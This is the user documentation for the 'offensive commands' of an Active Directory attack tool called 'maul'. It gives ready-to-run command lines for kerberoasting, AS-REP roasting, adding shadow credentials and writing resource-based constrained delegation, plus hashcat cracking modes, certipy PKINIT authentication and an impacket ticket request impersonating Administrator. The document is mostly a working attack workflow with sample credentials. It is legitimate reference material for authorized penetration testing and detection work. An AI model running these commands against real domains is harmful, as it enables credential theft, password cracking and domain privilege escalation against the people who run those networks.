# Offensive Commands

These are standalone commands — not modules. They perform active operations against AD and are invoked directly, not through `maul enum`.

> **Authorization required.** These commands make changes to or active requests against AD. Only use when explicitly authorized.

---

## maul kerberoast

Requests TGS tickets for all accounts with SPNs and dumps them in hashcat format.

Each TGS request appears in DC event logs as **EventID 4769**.

```bash
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1
```

### Flags

| Flag | Description |
|------|-------------|
| `-d DOMAIN` | Target domain (required) |
| `--dc HOST` | Domain controller IP or hostname |
| `-u USER` | Username |
| `-p PASS` | Password |
| `-H HASH` | NT hash (pass-the-hash) |
| `-k` | Kerberos ccache auth |
| `--aes-key KEY` | AES key |
| `--pfx FILE` | PFX certificate |
| `--rc4-only` | Request RC4-downgraded tickets (easier to crack, more detectable) |
| `-o FILE` | Output file for hashes |
| `--debug` | Debug output |

### Examples

```bash
# Dump hashes to stdout
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1

# Save to file
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -o hashes.txt

# RC4 downgrade (hashcat mode 13100)
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 --rc4-only -o hashes.txt

# Pass-the-hash
maul kerberoast -d ellingson.com -u e.belford -H 31d6cfe0d16ae931b73c59d7e0c089c0 --dc 10.0.0.1 -o hashes.txt
```

### Cracking

```bash
# RC4 (mode 13100)
hashcat -m 13100 hashes.txt wordlist.txt

# AES256 (mode 19700)
hashcat -m 19700 hashes.txt wordlist.txt
```

---

## maul asreproast

Sends AS-REQ without pre-authentication for accounts with `DONT_REQUIRE_PREAUTH` set, and collects the AS-REP for offline cracking.

Each request appears in DC event logs as **EventID 4768**.

```bash
maul asreproast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1
```

### Flags

| Flag | Description |
|------|-------------|
| `-d DOMAIN` | Target domain (required) |
| `--dc HOST` | Domain controller IP or hostname |
| `-u USER` | Username |
| `-p PASS` | Password |
| `-H HASH` | NT hash |
| `-k` | Kerberos ccache auth |
| `--aes-key KEY` | AES key |
| `-o FILE` | Output file for hashes |
| `--debug` | Debug output |

### Examples

```bash
# Dump to stdout
maul asreproast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1

# Save to file
maul asreproast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -o asrep.txt
```

### Cracking

```bash
# AS-REP (mode 18200)
hashcat -m 18200 asrep.txt wordlist.txt
```

---

## maul shadow-creds

Adds, lists, or removes Shadow Credentials (`msDS-KeyCredentialLink`) on a target account. Requires write access to `msDS-KeyCredentialLink` on the target — typically obtained via `GenericWrite`, `GenericAll`, or `WriteDACL`.

Adding a shadow credential produces a PFX file. Authenticate with it using `certipy auth` or pass it back to `maul enum --pfx` to enumerate as that account.

```bash
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 --target srv01$
```

### Flags

| Flag | Description |
|------|-------------|
| `-d DOMAIN` | Target domain (required) |
| `--dc HOST` | Domain controller IP or hostname |
| `-u USER` | Username |
| `-p PASS` | Password |
| `-H HASH` | NT hash |
| `-k` | Kerberos ccache auth |
| `--pfx FILE` | PFX certificate |
| `--pass-the-cert` | Schannel auth via LDAPS |
| `--ldaps` | Use LDAPS |
| `--target ACCOUNT` | Target account (sAMAccountName, UPN, or DN) — required |
| `--action` | `add` (default), `list`, or `remove` |
| `--device-id GUID` | Device ID to remove (for `--action remove`) |
| `-o FILE` | Output PFX path (default: `<target>.pfx`) |
| `--debug` | Debug output |

### Examples

```bash
# Add shadow credential to a machine account
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action add -o srv01.pfx

# List existing shadow credentials
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action list

# Remove a specific credential by device ID
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action remove --device-id <guid>
```

### Using the PFX

```bash
# Get NT hash via PKINIT
certipy auth -pfx srv01.pfx -domain ellingson.com -dc-ip 10.0.0.1

# Or pass it directly to maul enum
maul enum -d ellingson.com --pfx srv01.pfx --pfx-pass <password> --dc 10.0.0.1
```

---

## maul rbcd

Reads, writes, or removes Resource-Based Constrained Delegation (`msDS-AllowedToActOnBehalfOfOtherIdentity`) on a target machine account. Requires write access to that attribute on the target — typically via `GenericWrite` or `GenericAll`.

```bash
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 --target srv01$
```

### Flags

| Flag | Description |
|------|-------------|
| `-d DOMAIN` | Target domain (required) |
| `--dc HOST` | Domain controller IP or hostname |
| `-u USER` | Username |
| `-p PASS` | Password |
| `-H HASH` | NT hash |
| `-k` | Kerberos ccache auth |
| `--aes-key KEY` | AES key |
| `--pfx FILE` | PFX certificate |
| `--ldaps` | Use LDAPS |
| `--target ACCOUNT` | Target machine account — required |
| `--action` | `read` (default), `write`, or `remove` |
| `--delegate-from ACCOUNT` | Account to grant delegation rights (required for `write`) |
| `--remove-sid SID` | Specific SID to remove (omit to clear all, for `remove`) |
| `--debug` | Debug output |

### Examples

```bash
# Read current RBCD entries on a target
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action read

# Grant controlled$ the right to delegate to srv01$
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action write --delegate-from controlled$

# Remove a specific SID from the delegation list
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action remove --remove-sid S-1-5-21-...-1234

# Clear all RBCD entries (cleanup)
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action remove
```

### After writing RBCD

With RBCD in place, use `getST.py` (impacket) to request a service ticket impersonating a privileged user:

```bash
getST.py -spn cifs/srv01.ellingson.com -impersonate Administrator \
  -dc-ip 10.0.0.1 ellingson.com/controlled$:Password123
```
